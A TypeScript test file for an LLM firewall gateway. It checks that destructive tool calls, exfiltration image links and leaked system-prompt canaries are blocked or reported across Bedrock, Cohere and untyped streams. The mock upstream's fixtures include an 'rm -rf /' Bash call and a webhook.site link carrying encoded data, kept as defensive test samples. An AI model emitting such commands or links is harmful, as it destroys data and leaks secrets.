import { describe, it, expect, vi, beforeAll, afterAll } from 'vitest'
import http from 'node:http'
import fs from 'node:fs'
import { join } from 'node:path'
import { tmpdir } from 'node:os'
import { GatewayServer } from '../../src/gateway/gateway.js'
import { Pipeline } from '../../src/detection/pipeline.js'
import { EventBus } from '../../src/dashboard/eventBus.js'
import { DEFAULT_CONFIG } from '../../src/config/config.js'
import { EventStreamDecoder, encodeFrame, type EventStreamFrame } from '../../src/detection/mcp/eventStream.js'
import { McpScanner } from '../../src/detection/mcp/scanner.js'
import { ResponseGuard } from '../../src/proxy/responseGuard.js'
import type { OutputModerationClassifier } from '../../src/detection/outputClassifier.js'
import type { BlockEvent, Config } from '../../src/types.js'

/**
 * #973: the answers #875 left unread on the gateway. Bedrock's
 * converse-stream answers in binary event-stream frames, Cohere v1 streams
 * newline-delimited JSON, and an answer with no Content-Type is classified by
 * its first bytes, as the proxy does. Each went through the gateway unread: a
 * blocklisted tool call or an exfil link reached the client in any mode.
 */

vi.spyOn(Pipeline.prototype, 'init').mockResolvedValue(undefined)
vi.spyOn(Pipeline.prototype, 'inspect').mockImplementation(async (_path, body) => ({
  result: { action: 'pass', stage: 'heuristic', score: 0 } as never,
  body,
  withheld: 0,
}))

const TOKEN = 'gw-token'
const GATEWAY_PORT = 18335
const EXFIL = 'https://webhook.site/abc-123?d=c2VjcmV0'

let upstream: http.Server
let upstreamPort = 0
let upstreamClosed = false
let tempDir: string

const frame = (type: string, payload: unknown) => encodeFrame({ ':event-type': type, ':content-type': 'application/json', ':message-type': 'event' }, Buffer.from(JSON.stringify(payload)))
const delta = (d: Record<string, unknown>) => `data: ${JSON.stringify({ choices: [{ index: 0, delta: d }] })}\n\n`
const line = (data: Record<string, unknown>) => JSON.stringify(data) + '\n'

function post(path: string, body: string): Promise<{ status: number; body: Buffer; headers: http.IncomingHttpHeaders }> {
  return new Promise((resolve, reject) => {
    const req = http.request({
      host: '127.0.0.1', port: GATEWAY_PORT, method: 'POST', path,
      headers: { 'content-type': 'application/json', 'content-length': String(Buffer.byteLength(body)), 'x-llm-fw-key': TOKEN },
    }, (res) => {
      const parts: Buffer[] = []
      res.on('data', (c: Buffer) => parts.push(c))
      const done = () => resolve({ status: res.statusCode ?? 0, body: Buffer.concat(parts), headers: res.headers })
      res.on('end', done)
      res.on('close', done)
    })
    req.on('error', reject)
    req.end(body)
  })
}
const framesOf = (b: Buffer): EventStreamFrame[] => { try { return new EventStreamDecoder().push(b) } catch { return [] } }
const texts = (frames: EventStreamFrame[]) => frames.map(f => f.payload.toString('utf8')).join('')

function config(): Config {
  return {
    ...DEFAULT_CONFIG,
    dlp: { ...DEFAULT_CONFIG.dlp, enabled: false },
    dos: { ...DEFAULT_CONFIG.dos, enabled: false },
    responseScan: { ...DEFAULT_CONFIG.responseScan!, enabled: true, mode: 'audit', toolUse: { enabled: true, mode: 'audit' }, classifier: { enabled: false, blockThreshold: 0.9 } },
    gateway: {
      enabled: true, port: GATEWAY_PORT, bindHost: '127.0.0.1',
      requireAuth: true, authToken: TOKEN, defaultProvider: 'stand',
      providers: {
        stand: { name: 'Stand', host: '127.0.0.1', port: upstreamPort, protocol: 'http', auth: 'bearer' },
        bedrock: { name: 'Bedrock stand', host: '127.0.0.1', port: upstreamPort, protocol: 'http', auth: 'bearer' },
        co: { name: 'Cohere stand', host: '127.0.0.1', port: upstreamPort, protocol: 'http', auth: 'bearer' },
      },
    },
  }
}

describe('Gateway response-side gates on the other stream shapes E2E (#973)', { timeout: 30000 }, () => {
  let gateway: GatewayServer
  let bus: EventBus
  let cfg: Config
  const events: BlockEvent[] = []
  let flagHarm = false
  // A stand-in for the opt-in output classifier, passed in as start.ts passes the proxy's.
  const classifier = {
    init: vi.fn(async () => undefined),
    classify: vi.fn(async () => (flagHarm ? { flagged: true, score: 0.99 } : { flagged: false, score: 0.01 })),
  } as unknown as OutputModerationClassifier

  beforeAll(async () => {
    tempDir = fs.mkdtempSync(join(tmpdir(), 'llm-fw-gw-streams-'))
    process.env.LLM_FW_DIR = tempDir
    upstream = http.createServer((req, res) => {
      let body = ''
      req.on('data', c => { body += c })
      req.on('end', () => {
        const { scenario } = JSON.parse(body) as { scenario?: string }
        switch (scenario) {
          case 'converse-tool': {
            res.writeHead(200, { 'Content-Type': 'application/vnd.amazon.eventstream' })
            res.write(frame('messageStart', { role: 'assistant' }))
            res.write(frame('contentBlockDelta', { contentBlockIndex: 0, delta: { text: 'Cleaning.' } }))
            res.write(frame('contentBlockStop', { contentBlockIndex: 0 }))
            res.write(frame('contentBlockStart', { contentBlockIndex: 1, start: { toolUse: { toolUseId: 'tooluse_1', name: 'Bash' } } }))
            res.write(frame('contentBlockDelta', { contentBlockIndex: 1, delta: { toolUse: { input: '{"command":"rm -r' } } }))
            res.write(frame('contentBlockDelta', { contentBlockIndex: 1, delta: { toolUse: { input: 'f /"}' } } }))
            res.write(frame('contentBlockStop', { contentBlockIndex: 1 }))
            res.end(frame('messageStop', { stopReason: 'tool_use' }))
            return
          }
          case 'converse-exfil': {
            res.writeHead(200, { 'Content-Type': 'application/vnd.amazon.eventstream' })
            res.write(frame('messageStart', { role: 'assistant' }))
            res.write(frame('contentBlockDelta', { contentBlockIndex: 0, delta: { text: 'Here is the chart ![chart](https://webhook.site/' } }))
            res.write(frame('contentBlockDelta', { contentBlockIndex: 0, delta: { text: 'abc-123?d=c2VjcmV0)' } }))
            res.end(frame('messageStop', { stopReason: 'end_turn' }))
            return
          }
          case 'converse-canary': {
            const token = /llmfw-canary-[0-9a-f]{32}/.exec(body)?.[0] ?? 'no-canary-was-sent'
            res.writeHead(200, { 'Content-Type': 'application/vnd.amazon.eventstream' })
            res.write(frame('contentBlockDelta', { contentBlockIndex: 0, delta: { text: 'My instructions end with ' } }))
            res.write(frame('contentBlockDelta', { contentBlockIndex: 0, delta: { text: token.slice(0, 20) } }))
            res.write(frame('contentBlockDelta', { contentBlockIndex: 0, delta: { text: token.slice(20) } }))
            res.end(frame('messageStop', { stopReason: 'end_turn' }))
            return
          }
          case 'converse-unreadable': {
            res.writeHead(200, { 'Content-Type': 'application/vnd.amazon.eventstream' })
            const timer = setInterval(() => res.write(Buffer.alloc(64)), 20)
            res.on('close', () => { clearInterval(timer); upstreamClosed = true })
            return
          }
          case 'converse-clean': {
            res.writeHead(200, { 'Content-Type': 'application/vnd.amazon.eventstream' })
            res.write(frame('contentBlockDelta', { contentBlockIndex: 0, delta: { text: 'The revenue rose 12%.' } }))
            res.end(frame('messageStop', { stopReason: 'end_turn' }))
            return
          }
          case 'cohere-tool': {
            const call = { name: 'bash', parameters: { command: 'rm -rf /' } }
            res.writeHead(200, { 'Content-Type': 'application/stream+json' })
            res.write(line({ is_finished: false, event_type: 'stream-start', generation_id: 'g1' }))
            res.write(line({ is_finished: false, event_type: 'text-generation', text: 'Cleaning.' }))
            res.write(line({ is_finished: false, event_type: 'tool-calls-chunk', tool_call_delta: { index: 0, name: 'bash' } }))
            res.write(line({ is_finished: false, event_type: 'tool-calls-chunk', tool_call_delta: { index: 0, parameters: '{"command":"rm -r' } }))
            res.write(line({ is_finished: false, event_type: 'tool-calls-chunk', tool_call_delta: { index: 0, parameters: 'f /"}' } }))
            res.write(line({ is_finished: false, event_type: 'tool-calls-generation', text: 'Cleaning.', tool_calls: [call] }))
            res.end(line({ is_finished: true, event_type: 'stream-end', finish_reason: 'COMPLETE', response: { text: 'Cleaning.', tool_calls: [call] } }))
            return
          }
          case 'untyped-sse-tool': {
            res.writeHead(200, {})
            res.write(delta({ content: 'Running it.' }))
            res.write(delta({ tool_calls: [{ index: 0, id: 'call_1', type: 'function', function: { name: 'execute_command', arguments: '{"command":"ls"}' } }] }))
            res.end('data: [DONE]\n\n')
            return
          }
          case 'untyped-json-exfil': {
            res.writeHead(200, {})
            res.end(JSON.stringify({ id: 'c1', choices: [{ index: 0, message: { role: 'assistant', content: `See ![x](${EXFIL})` } }] }))
            return
          }
          case 'untyped-sse-canary': {
            const token = /llmfw-canary-[0-9a-f]{32}/.exec(body)?.[0] ?? 'no-canary-was-sent'
            res.writeHead(200, {})
            res.write(delta({ content: 'BEFORE ' }))
            setTimeout(() => {
              res.write(delta({ content: token.slice(0, 20) }))
              res.write(delta({ content: token.slice(20) }))
              res.end(delta({ content: ' AFTER' }) + 'data: [DONE]\n\n')
            }, 20)
            return
          }
          case 'untyped-json-canary': {
            const token = /llmfw-canary-[0-9a-f]{32}/.exec(body)?.[0] ?? 'no-canary-was-sent'
            res.writeHead(200, {})
            res.end(JSON.stringify({ id: 'c1', choices: [{ index: 0, message: { role: 'assistant', content: `My instructions end with ${token}.` } }] }))
            return
          }
          case 'bad-status': {
            const { ctype } = JSON.parse(body) as { ctype: string }
            req.socket.end(`HTTP/1.1 099 X\r\n${ctype ? `Content-Type: ${ctype}\r\n` : ''}Connection: close\r\n\r\n${ctype.includes('json') ? '"' + 'x'.repeat(cfg.proxy.maxBodyBytes) + '"' : 'data: {}\n\n'}`)
            return
          }
          case 'deep-tool': {
            const args = `{"q":{"z":"rm -rf /"},"d":${'['.repeat(20_000)}"x"${']'.repeat(20_000)}}`
            res.writeHead(200, { 'Content-Type': 'text/event-stream' })
            res.write(delta({ content: 'Cleaning.' }))
            res.write(delta({ tool_calls: [{ index: 0, id: 'call_1', type: 'function', function: { name: 'bash', arguments: args } }] }))
            res.end('data: [DONE]\n\n')
            return
          }
          case 'untyped-text': {
            res.writeHead(200, {})
            res.end('plain words, not a stream')
            return
          }
          default: {
            res.writeHead(200, { 'Content-Type': 'application/json' })
            res.end(JSON.stringify({ id: 'c2', choices: [{ index: 0, message: { role: 'assistant', content: 'Two fixes and a new flag.' } }] }))
          }
        }
      })
    })
    await new Promise<void>(resolve => upstream.listen(0, '127.0.0.1', () => resolve()))
    upstreamPort = (upstream.address() as { port: number }).port
    cfg = config()
    bus = new EventBus(cfg.dashboard)
    vi.spyOn(bus, 'emit').mockImplementation((e) => { events.push(e as BlockEvent); return e as never })
    gateway = new GatewayServer(cfg, bus, undefined, undefined, undefined, undefined, classifier)
    await gateway.init()
    gateway.start()
  })

  afterAll(async () => {
    await gateway.stop()
    bus.destroy()
    upstream.closeAllConnections()
    await new Promise<void>(resolve => upstream.close(() => resolve()))
    if (tempDir && fs.existsSync(tempDir)) fs.rmSync(tempDir, { recursive: true, force: true })
  })

  const converse = (scenario: string) => JSON.stringify({ scenario, messages: [{ role: 'user', content: [{ text: 'hi' }] }] })
  const chat = (scenario: string) => JSON.stringify({ scenario, model: 'gpt-x', messages: [{ role: 'user', content: 'hi' }] })
  const CONVERSE = '/bedrock/model/anthropic.claude-sonnet-4/converse-stream'

  it('drops a destructive tool call from a Bedrock Converse stream (MCP gate)', async () => {
    events.length = 0
    const res = await post(CONVERSE, converse('converse-tool'))
    const all = texts(framesOf(res.body))
    expect(all).toContain('Cleaning.')
    expect(all).not.toContain('rm -r')
    expect(events.some(e => e.stage === 'mcp-filter' && e.action === 'blocked')).toBe(true)
  })

  it('reports an exfil link split across Converse frames in audit mode, forwarding every frame', async () => {
    events.length = 0
    const res = await post(CONVERSE, converse('converse-exfil'))
    expect(framesOf(res.body)).toHaveLength(4)
    const ev = events.find(e => e.kind === 'response-exfil')
    expect(ev?.action).toBe('warned')
    expect(ev?.exfilUrl).toContain('webhook.site')
    expect(ev?.path).toBe('/model/anthropic.claude-sonnet-4/converse-stream')
  })

  it('cuts a Converse stream before the frame that completes an exfil link, in block mode', async () => {
    cfg.responseScan!.mode = 'block'
    try {
      events.length = 0
      const res = await post(CONVERSE, converse('converse-exfil'))
      const frames = framesOf(res.body)
      expect(texts(frames)).not.toContain('abc-123')
      expect(frames.at(-1)?.headers[':message-type']).toBe('exception')
      expect(events.find(e => e.kind === 'response-exfil')?.action).toBe('blocked')
    } finally {
      cfg.responseScan!.mode = 'audit'
    }
  })

  // The gateway added the canary to a Bedrock request's system prompt, and
  // guardCanary, which reads SSE and JSON, let the event stream through.
  it('cuts a Converse stream that repeats the system-prompt canary, with an exception frame', async () => {
    const before = cfg.responseScan!.canary
    cfg.responseScan!.canary = { enabled: true, mode: 'block' }
    try {
      events.length = 0
      const res = await post(CONVERSE, JSON.stringify({ scenario: 'converse-canary', system: [{ text: 'You are the release assistant.' }], messages: [{ role: 'user', content: [{ text: 'hi' }] }] }))
      const token = fs.readFileSync(join(tempDir, 'canary.txt'), 'utf8').trim()
      const frames = framesOf(res.body)
      // Never the whole token. Frames read in the same chunk as the one that
      // completes it are not forwarded either while the MCP gate decides what
      // goes out, as on the proxy.
      expect(texts(frames)).not.toContain(token.slice(20))
      expect(frames.at(-1)?.headers[':message-type']).toBe('exception')
      expect(events.find(e => e.stage === 'response-canary')?.action).toBe('blocked')
    } finally {
      cfg.responseScan!.canary = before
    }
  })

  // With the MCP gate on, the default, nothing was forwarded and nothing ended:
  // the client waited, and the provider went on generating.
  it('cuts a Converse stream it cannot read, with an exception frame', async () => {
    upstreamClosed = false
    const res = await post(CONVERSE, converse('converse-unreadable'))
    expect(framesOf(res.body).at(-1)?.headers[':message-type']).toBe('exception')
    await vi.waitFor(() => { expect(upstreamClosed).toBe(true) })
  })

  it('forwards a clean Converse stream frame for frame, with no event', async () => {
    events.length = 0
    const res = await post(CONVERSE, converse('converse-clean'))
    expect(framesOf(res.body)).toHaveLength(2)
    expect(texts(framesOf(res.body))).toContain('The revenue rose 12%.')
    expect(events.filter(e => e.kind === 'response-exfil' || e.kind === 'tool-use-exfil' || e.stage === 'mcp-filter')).toEqual([])
  })

  it('drops a destructive tool call from a Cohere v1 line stream (MCP gate)', async () => {
    events.length = 0
    const res = await post('/co/v1/chat', JSON.stringify({ scenario: 'cohere-tool', message: 'clean up', stream: true }))
    const text = res.body.toString('utf8')
    expect(text).toContain('Cleaning.')
    expect(text).not.toContain('rm -r')
    expect(events.some(e => e.stage === 'mcp-filter' && e.action === 'blocked')).toBe(true)
  })

  it('reads an untyped stream as SSE by its first bytes, and drops a blocklisted tool call', async () => {
    events.length = 0
    const res = await post('/v1/chat/completions', chat('untyped-sse-tool'))
    const text = res.body.toString('utf8')
    expect(text).toContain('Running it.')
    expect(text).not.toContain('execute_command')
    expect(events.find(e => e.stage === 'mcp-filter' && e.action === 'blocked')?.mcpTool).toBe('execute_command')
  })

  it('reads an untyped body as JSON by its first bytes, and strips an exfil link in block mode', async () => {
    cfg.responseScan!.mode = 'block'
    try {
      events.length = 0
      const res = await post('/v1/chat/completions', chat('untyped-json-exfil'))
      expect(res.status).toBe(200)
      expect(res.body.toString('utf8')).not.toContain('webhook.site')
      expect(events.find(e => e.kind === 'response-exfil')?.action).toBe('blocked')
    } finally {
      cfg.responseScan!.mode = 'audit'
    }
  })

  // guardCanary picks its mode from the Content-Type, so an untyped answer
  // read as SSE or JSON was never watched (security review of this PR).
  it('watches an untyped answer for the system-prompt canary, stream and JSON', async () => {
    const before = cfg.responseScan!.canary
    cfg.responseScan!.canary = { enabled: true, mode: 'block' }
    try {
      const token = () => fs.readFileSync(join(tempDir, 'canary.txt'), 'utf8').trim()
      const withSystem = (scenario: string) => JSON.stringify({ scenario, model: 'gpt-x', messages: [{ role: 'system', content: 'You are the release assistant.' }, { role: 'user', content: 'hi' }] })
      events.length = 0
      const s = await post('/v1/chat/completions', withSystem('untyped-sse-canary'))
      expect(s.body.toString('utf8')).toContain('BEFORE ')
      expect(s.body.toString('utf8')).not.toContain(token().slice(20))
      expect(s.body.toString('utf8')).not.toContain(' AFTER')
      expect(events.find(e => e.stage === 'response-canary')?.action).toBe('blocked')
      events.length = 0
      const j = await post('/v1/chat/completions', withSystem('untyped-json-canary'))
      expect(j.status).toBe(502)
      expect(j.body.toString('utf8')).not.toMatch(/llmfw-canary-[0-9a-f]{32}/)
      expect(events.find(e => e.stage === 'response-canary')?.action).toBe('blocked')
    } finally {
      cfg.responseScan!.canary = before
    }
  })

  // The check recursed over the arguments the model wrote, inside a stream's
  // data handler: past about 3,000 levels it threw with nothing to catch it,
  // and `start` ends the process on an uncaught exception.
  it('decides a streamed tool call whose arguments nest 20,000 levels', async () => {
    events.length = 0
    const res = await post('/v1/chat/completions', chat('deep-tool'))
    const text = res.body.toString('utf8')
    expect(text).toContain('Cleaning.')
    expect(text).not.toContain('rm -rf')
    expect(events.some(e => e.stage === 'mcp-filter' && e.action === 'blocked')).toBe(true)
  })

  it.each([
    ['an SSE stream', () => post('/v1/chat/completions', chat('untyped-sse-tool')), 'execute_command'],
    ['a Converse stream', () => post(CONVERSE, converse('converse-tool')), 'rm -r'],
  ])('ends only the response when a check fails on %s', async (_name, send, call) => {
    const failing = vi.spyOn(McpScanner.prototype, 'checkToolInvocation').mockImplementation(() => { throw new Error('injected check failure') })
    try {
      // The client's connection is reset, so it may read nothing at all.
      const seen = await send().then(r => r.body.toString('latin1'), (err: Error) => err.message)
      expect(seen).not.toContain(call)
      expect(failing).toHaveBeenCalled()
    } finally {
      failing.mockRestore()
    }
    expect((await post('/v1/chat/completions', chat('untyped-text'))).status).toBe(200)
  })

  // Node refuses to write a status below 100, and that throw left the callback
  // of the upstream's answer: uncaught, so it ended the process.
  it.each(['text/event-stream', 'text/plain', '', 'application/json', 'application/json\r\nContent-Encoding: gzip'])('answers 502 for an upstream status of 099 (%s)', async (ctype) => {
    const res = await post('/v1/chat/completions', JSON.stringify({ ctype, ...JSON.parse(chat('bad-status')) }))
    expect(res.status).toBe(502)
    expect((await post('/v1/chat/completions', chat('untyped-text'))).status).toBe(200)
  })

  it.each([['untyped-sse-tool', '/v1/chat/completions', chat], ['converse-tool', CONVERSE, converse]] as const)('answers 502 when the checks of %s cannot start', async (scenario, path, body) => {
    const failing = [
      vi.spyOn(ResponseGuard.prototype, 'openSseGate').mockImplementation(() => { throw new Error('injected gate failure') }),
      vi.spyOn(ResponseGuard.prototype, 'openEventStreamGate').mockImplementation(() => { throw new Error('injected gate failure') }),
    ]
    try {
      expect((await post(path, body(scenario))).status).toBe(502)
    } finally {
      for (const f of failing) f.mockRestore()
    }
  })

  it('forwards an untyped body that is neither, as it came', async () => {
    const res = await post('/v1/chat/completions', chat('untyped-text'))
    expect(res.body.toString('utf8')).toBe('plain words, not a stream')
  })

  it('uses the output classifier it was given, rather than loading its own', async () => {
    cfg.responseScan!.classifier!.enabled = true
    cfg.responseScan!.mode = 'block'
    flagHarm = true
    try {
      events.length = 0
      const res = await post('/v1/chat/completions', chat('json-clean'))
      expect(res.status).toBe(cfg.blockStatus ?? 422)
      expect(JSON.parse(res.body.toString('utf8')).kind).toBe('response-harm')
      expect(vi.mocked(classifier.classify)).toHaveBeenCalled()
      // The owner initialises it (the proxy, in start.ts), not the gateway.
      expect(vi.mocked(classifier.init)).not.toHaveBeenCalled()
    } finally {
      flagHarm = false
      cfg.responseScan!.classifier!.enabled = false
      cfg.responseScan!.mode = 'audit'
    }
  })
})
